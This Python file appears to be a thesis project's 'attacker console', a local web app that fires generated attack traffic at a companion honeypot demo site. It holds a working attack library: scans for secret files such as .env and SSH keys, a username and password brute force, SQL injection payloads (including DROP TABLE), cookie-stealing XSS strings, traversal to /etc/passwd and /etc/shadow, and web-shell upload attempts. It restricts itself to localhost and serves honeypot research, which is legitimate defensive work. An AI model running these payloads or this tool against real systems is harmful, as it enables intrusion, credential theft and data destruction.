"""attacker_console.py - SEGMENT 2: the ATTACKER SYSTEM (red-team console, a separate program).
Run:  python attacker_console.py      then open  http://localhost:8082
From here you launch attacks against the DEMO WEBSITE (segment 1). SAFETY: it refuses any target that is
not this PC (127.0.0.1 / localhost), so it can never be used against anyone else. No pip packages needed."""
import json, os, random, threading, time, urllib.parse, urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

PORT = int(os.environ.get("ATTACK_PORT", "8082"))
SITE_PORT = int(os.environ.get("SITE_PORT", "8081"))
UA = {"User-Agent": "ThesisLabAttackConsole/1.0"}
OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))
STATE = {"running": False, "kind": "", "done": 0, "total": 0, "sent": 0, "log": []}
LOCK = threading.Lock()

# ---------------- ATTACK LIBRARY (generated combinations, ~580 distinct requests) ----------------
RECON_FILES = [".env", ".env.bak", ".git/config", ".git/HEAD", ".svn/entries", ".htaccess", ".htpasswd", "wp-config.php.bak",
               "config.php", "config.json", "config.yml", "web.config", "backup.zip", "backup.sql", "db.sql", "dump.sql",
               "database.sql.gz", ".aws/credentials", ".ssh/id_rsa", "id_rsa", "phpinfo.php", "adminer.php", "shell.php",
               "server-status", "actuator/env"]
RECON_DIRS = ["/", "/old/", "/backup/", "/admin/"]
RECON_EXTRA = ["/wp-login.php", "/wp-admin/", "/xmlrpc.php", "/phpmyadmin/", "/cgi-bin/test.cgi", "/console", "/debug"]
USERS = ["admin", "root", "administrator", "test", "user", "guest", "manager", "support", "operator", "webmaster",
         "demo", "info", "sysadmin", "backup", "oracle"]
PASS = ["admin", "123456", "password", "admin123", "letmein", "qwerty", "root", "toor", "12345678", "welcome",
        "123456789", "111111", "abc123", "password1", "changeme", "iloveyou", "000000", "Passw0rd", "secret", "admin@123"]
SQLI_PAY = ["1' OR '1'='1", "1' OR 1=1 --", "1 UNION SELECT username,password FROM users--", "' UNION SELECT NULL,NULL--",
            "admin'--", "1; DROP TABLE users;--", "1' AND SLEEP(5)--", "1' AND 1=1 --", "' OR 'a'='a",
            "1 AND (SELECT COUNT(*) FROM information_schema.tables)>0", "1' UNION SELECT table_name FROM information_schema.tables--", "x' OR 1=1;--"]
SQLI_AT = ["/products?id=", "/search?q=", "/item?id=", "/category?name=", "/user?id=", "/order?ref="]
XSS_PAY = ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "<svg onload=alert(1)>", "javascript:alert(document.cookie)",
           "<body onload=alert(1)>", "\"><script>alert(document.domain)</script>", "<iframe src=javascript:alert(1)>",
           "<input onfocus=alert(1) autofocus>", "<a onclick=alert(1)>x</a>", "<div onmouseover=alert(1)>x</div>"]
XSS_AT = ["/search?q=", "/comment?text=", "/contact?name=", "/products?review=", "/feedback?msg="]
TRAV_PAY = ["../../etc/passwd", "../../../etc/passwd", "....//....//etc/passwd", "..%2f..%2fetc%2fpasswd", "%2e%2e/%2e%2e/etc/passwd",
            "../../boot.ini", "../../etc/shadow", "..\\..\\windows\\win.ini", "../../../../etc/hosts", "../../../../windows/win.ini"]
TRAV_AT = ["/download?file=", "/static/", "/view?page=", "/include?path=", "/image?name="]

def build_library():
    lib = {"scan": [], "brute": [], "sqli": [], "xss": [], "trav": []}
    lib["scan"] = [("GET", d + f, None) for d in RECON_DIRS for f in RECON_FILES] + [("GET", p, None) for p in RECON_EXTRA]
    lib["brute"] = [("POST", "/login", urllib.parse.urlencode({"username": u, "password": p}).encode()) for u in USERS for p in PASS]
    lib["sqli"] = [("GET", at + pay, None) for at in SQLI_AT for pay in SQLI_PAY]
    lib["xss"] = [("GET", at + pay, None) for at in XSS_AT for pay in XSS_PAY]
    lib["trav"] = [("GET", at + pay, None) for at in TRAV_AT for pay in TRAV_PAY]
    return lib

LIB = build_library()
NORMAL = [("GET", p, None) for p in ["/", "/about", "/contact", "/products?id=1", "/products?id=2", "/products?id=3", "/admin"]]
LIB["honey"] = [("GET", "/robots.txt", None), ("GET", "/internal/credentials.txt", None), ("GET", "/backup/customers_full.sql", None),
                ("GET", "/api/keys.json", None), ("GET", "/staff/passwords.txt", None),
                ("POST", "/login", b"username=backup_admin&password=Backup%232024")]      # reuse of the credential found in the bait file
LIB_TOTAL = sum(len(v) for v in LIB.values())

def base_ok(target):
    u = urllib.parse.urlparse(target)
    return u.scheme == "http" and u.hostname in ("127.0.0.1", "localhost") and u.port is not None

def send(target, method, path, data=None):
    url = target.rstrip("/") + urllib.parse.quote(path, safe="/?=&:;,'<>()@*!$-_.~%+ ").replace(" ", "%20")
    req = urllib.request.Request(url, data=data, headers=UA, method=method)
    try:
        with OPENER.open(req, timeout=6) as r: code, body = r.status, r.read(400)
    except urllib.error.HTTPError as e: code, body = e.code, e.read(400)
    except Exception as e: return None, str(e)
    return code, body.decode("utf-8", "replace")

def send_c(target, method, path, data=None, cookie=None):
    """Like send() but can carry a session cookie and returns the Set-Cookie value (for the post-login scenario)."""
    h = dict(UA)
    if cookie: h["Cookie"] = cookie
    req = urllib.request.Request(target.rstrip("/") + path, data=data, headers=h, method=method)
    try:
        with OPENER.open(req, timeout=6) as r: return r.status, (r.headers.get("Set-Cookie") or "").split(";")[0]
    except urllib.error.HTTPError as e: return e.code, ""
    except Exception as e: return None, str(e)

POSTLOGIN = [("GET", "/admin/panel", None), ("GET", "/admin/users", None), ("GET", "/admin/orders", None), ("GET", "/admin/settings", None),
             ("GET", "/admin/export", None), ("GET", "/admin/upload", None), ("POST", "/admin/upload", b"filename=c99_shell.php"),
             ("POST", "/admin/upload", b"filename=backdoor.php"), ("GET", "/admin/logout", None)]

def worker_postlogin(target):
    with LOCK: STATE.update(running=True, kind="postlogin", done=0, total=1 + len(POSTLOGIN), log=[f"Post-login session -> {target}"])
    code, ck = send_c(target, "POST", "/login", b"username=admin&password=admin123")
    log(f"[1/{1 + len(POSTLOGIN)}] login admin/admin123  ->  {code}  cookie={'yes' if ck else 'NO'}")
    with LOCK: STATE["done"] = 1; STATE["sent"] += 1
    for i, (m, p, d) in enumerate(POSTLOGIN, 2):
        code, _ = send_c(target, m, p, d, cookie=ck or None)
        log(f"[{i}/{1 + len(POSTLOGIN)}] {m} {p}{'  [' + d.decode() + ']' if d else ''}  ->  {code}")
        with LOCK: STATE["done"] = i; STATE["sent"] += 1
        time.sleep(0.4)
    log("DONE")
    with LOCK: STATE["running"] = False

def log(line):
    with LOCK: STATE["log"] = (STATE["log"] + [line])[-300:]

def plan(kind, n, rnd):
    if kind == "sweep":                       # every attack in the library exactly once, shuffled
        items = [(k, m, p, d) for k, v in LIB.items() for (m, p, d) in v]
        rnd.shuffle(items); return items
    items = []
    for _ in range(n):
        k = kind if kind != "mixed" else rnd.choice(["scan"] * 3 + ["brute"] * 3 + ["sqli"] * 2 + ["xss", "trav", "normal"])
        m, p, d = rnd.choice(NORMAL if k == "normal" else LIB[k])
        items.append((k, m, p, d))
    return items

def worker(target, kind, n, seed=None):
    rnd = random.Random(seed)
    items = plan(kind, n, rnd)
    with LOCK: STATE.update(running=True, kind=kind, done=0, total=len(items), log=[f"Attack '{kind}' -> {target} ({len(items)} requests)"])
    for i, (k, m, p, d) in enumerate(items, 1):
        code, txt = send(target, m, p, d)
        shown = p if d is None else p + "  [" + d.decode() + "]"
        log(f"[{i}/{len(items)}] {k:5} {m} {shown}  ->  {code if code else 'ERROR ' + txt}")
        with LOCK: STATE["done"] = i; STATE["sent"] += 1
        time.sleep(rnd.uniform(0.02, 0.12))
    log("DONE")
    with LOCK: STATE["running"] = False

PAGE = r"""<!doctype html><meta charset=utf-8><meta name=viewport content="width=device-width,initial-scale=1">
<title>Attacker Console</title>
<style>
:root{--bg:#120b0f;--panel:#1d1118;--line:#3a1f2b;--ink:#f3e8ec;--mut:#b99aa8;--acc:#f43f5e;--acc2:#fb923c;--pre:#0a0508;--pretx:#fda4af}
*{box-sizing:border-box}body{margin:0;font-family:Segoe UI,Arial,sans-serif;background:var(--bg);color:var(--ink);font-size:16px}
header{padding:18px 32px;border-bottom:1px solid var(--line);background:linear-gradient(90deg,#120b0f,#3b0d1c)}
header h1{margin:0;font-size:26px;color:#fff}header h1 b{color:var(--acc)}header small{color:#d9a5b6}
main{max-width:1100px;margin:auto;padding:22px 32px}.card{background:var(--panel);border:1px solid var(--line);border-radius:12px;padding:18px;margin-bottom:16px}
.card h2{margin:0 0 12px;font-size:17px;color:var(--acc2);font-weight:600}
input,select{padding:10px;border:1px solid var(--line);border-radius:8px;background:var(--bg);color:var(--ink);font-size:16px}
button{background:var(--acc);color:#fff;border:0;border-radius:8px;padding:11px 18px;font-size:16px;font-weight:600;cursor:pointer;margin:4px 6px 4px 0}
button:disabled{background:#5b3a46;cursor:default}.sec{background:#7c2d12}
.grid{display:grid;grid-template-columns:repeat(auto-fill,minmax(210px,1fr));gap:10px}
.atk{border:1px solid var(--line);border-radius:10px;padding:12px}.atk b{color:#fff}.atk p{margin:4px 0 10px;font-size:13px;color:var(--mut)}
pre{background:var(--pre);color:var(--pretx);padding:12px;border-radius:8px;font-size:13px;height:300px;overflow:auto;margin:10px 0 0;white-space:pre-wrap;word-break:break-all}
.kpi{font-size:34px;font-weight:700;color:var(--acc)}.note{font-size:13px;color:var(--mut)}
footer{padding:20px;text-align:center;color:var(--mut);font-size:13px;border-top:1px solid var(--line)}
</style>
<header><h1>Attacker <b>Console</b> - Red-team system</h1>
<small>Separate system that attacks the demo website (segment 1). Localhost targets only. Used for the thesis honeypot demonstration.</small></header>
<main>
<div class=card><h2>Target</h2>
<input id=tg value="http://127.0.0.1:__SITE__" style="width:320px"> <span class=note>Only this PC (127.0.0.1 / localhost) is accepted.</span></div>
<div class=card><h2>Attack library</h2><span class=kpi id=lt>-</span> <span class=note>&nbsp;distinct attack requests, generated from combinations (payload x entry point, username x password). <span id=lb></span></span>
<div style="margin-top:10px"><button class=sec onclick="run('sweep')">Full sweep: send EVERY attack once</button> <span class=note>(ignores the number below)</span></div></div>
<div class=card><h2>Launch an attack</h2>Number of requests: <input id=n type=number value=30 min=1 max=5000 style="width:100px">
&nbsp; Seed (optional): <input id=sd placeholder="blank = random" style="width:150px"> <span class=note>same seed = same attack sequence</span>
<div class=grid style="margin-top:12px">
<div class=atk><b>Path scan</b><p>Probes for hidden files: /.env, /phpmyadmin, /.git... (107 paths)</p><button onclick="run('scan')">Run</button></div>
<div class=atk><b>Login brute force</b><p>15 usernames x 20 passwords = 300 guesses.</p><button onclick="run('brute')">Run</button></div>
<div class=atk><b>SQL injection</b><p>Sends payloads like ' OR '1'='1 and UNION SELECT.</p><button onclick="run('sqli')">Run</button></div>
<div class=atk><b>XSS</b><p>Sends script tags and event handlers.</p><button onclick="run('xss')">Run</button></div>
<div class=atk><b>Path traversal</b><p>Tries ../../etc/passwd style paths.</p><button onclick="run('trav')">Run</button></div>
<div class=atk><b>Post-login session</b><p>Logs in as admin/admin123, then browses the admin panel, exports data and uploads web-shell file names.</p><button class=sec onclick="run('postlogin')">Run</button></div>
<div class=atk><b>Honeytoken hunt</b><p>Reads robots.txt, opens the bait files it lists (fake secrets) and tries the credential found in them.</p><button class=sec onclick="run('honey')">Run</button></div>
<div class=atk><b>Mixed attack</b><p>A realistic blend of all of the above.</p><button class=sec onclick="run('mixed')">Run</button></div>
</div></div>
<div class=card><h2>Manual request (you are the attacker)</h2>
<select id=m><option>GET<option>POST</select>
<input id=p value="/search?q=' OR 1=1 --" style="width:420px"> <input id=b placeholder="POST body e.g. username=admin&password=123" style="width:340px">
<button onclick="custom()">Send</button><div class=note id=cr></div></div>
<div class=card><h2>Progress</h2><span class=kpi id=pg>idle</span> <span class=note>&nbsp; total requests sent this session: <b id=sn>0</b></span>
<pre id=lg>(no attack yet)</pre></div>
</main><footer>Attacker Console is a controlled lab tool. &copy; 2026 Rizwan Karim Lam, Daffodil International University.</footer>
<script>
const $=id=>document.getElementById(id);
async function run(k){const r=await (await fetch('/api/run?kind='+k+'&n='+$('n').value+'&seed='+encodeURIComponent($('sd').value)+'&target='+encodeURIComponent($('tg').value),{method:'POST'})).json();if(r.error)$('lg').textContent=r.error;poll()}
async function custom(){const r=await (await fetch('/api/custom',{method:'POST',body:JSON.stringify({target:$('tg').value,method:$('m').value,path:$('p').value,body:$('b').value})})).json();
 $('cr').textContent=r.error?r.error:('Response '+r.code+': '+r.text.slice(0,160).replace(/\s+/g,' '))}
async function poll(){try{const s=await (await fetch('/api/state')).json();
 $('pg').textContent=(s.running||s.done)?(s.done+' / '+s.total):'idle';$('sn').textContent=s.sent;
 document.querySelectorAll('button').forEach(b=>b.disabled=s.running);
 const L=$('lg'),bot=L.scrollTop+L.clientHeight>=L.scrollHeight-30;if(s.log.length){L.textContent=s.log.join('\n');if(bot)L.scrollTop=L.scrollHeight}}catch(e){}}
fetch('/api/library').then(r=>r.json()).then(l=>{$('lt').textContent=l.total;$('lb').textContent=Object.entries(l.by).map(e=>e[0]+': '+e[1]).join(' | ')});
poll();setInterval(poll,700);
</script>"""

class H(BaseHTTPRequestHandler):
    def log_message(self, *a): pass
    def out(self, body, ctype="application/json", code=200):
        b = body.encode() if isinstance(body, str) else body
        self.send_response(code); self.send_header("Content-Type", ctype); self.send_header("Content-Length", str(len(b)))
        self.end_headers(); self.wfile.write(b)
    def do_GET(self):
        if self.path == "/": return self.out(PAGE.replace("__SITE__", str(SITE_PORT)), "text/html; charset=utf-8")
        if self.path == "/api/library":
            return self.out(json.dumps({"total": LIB_TOTAL, "by": {k: len(v) for k, v in LIB.items()}}))
        if self.path == "/api/state":
            with LOCK: return self.out(json.dumps(STATE))
        self.out("not found", "text/plain", 404)
    def do_POST(self):
        u = urllib.parse.urlparse(self.path); q = urllib.parse.parse_qs(u.query)
        if u.path == "/api/run":
            target = (q.get("target") or [""])[0]
            if not base_ok(target): return self.out(json.dumps({"error": "REFUSED: target must be http://127.0.0.1:PORT or http://localhost:PORT"}))
            try: n = max(1, min(5000, int((q.get("n") or ["30"])[0])))
            except Exception: n = 30
            try: seed = int((q.get("seed") or [""])[0])
            except Exception: seed = None
            kind = (q.get("kind") or ["mixed"])[0]
            with LOCK:
                if STATE["running"]: return self.out(json.dumps({"error": "an attack is already running"}))
                STATE["running"] = True
            threading.Thread(target=(worker_postlogin if kind == "postlogin" else worker), args=((target,) if kind == "postlogin" else (target, kind, n, seed)), daemon=True).start()
            return self.out(json.dumps({"started": True}))
        if u.path == "/api/custom":
            d = json.loads(self.rfile.read(int(self.headers.get("Content-Length", 0) or 0)) or b"{}")
            if not base_ok(d.get("target", "")): return self.out(json.dumps({"error": "REFUSED: target must be this PC (127.0.0.1 / localhost)"}))
            m = "POST" if d.get("method") == "POST" else "GET"
            data = (d.get("body") or "").encode() if m == "POST" else None
            code, txt = send(d["target"], m, d.get("path") or "/", data)
            with LOCK: STATE["sent"] += 1
            return self.out(json.dumps({"error": txt} if code is None else {"code": code, "text": txt}))
        self.out("not found", "text/plain", 404)

if __name__ == "__main__":
    print(f"ATTACKER CONSOLE (segment 2): http://localhost:{PORT}   target: http://127.0.0.1:{SITE_PORT}")
    ThreadingHTTPServer(("127.0.0.1", PORT), H).serve_forever()
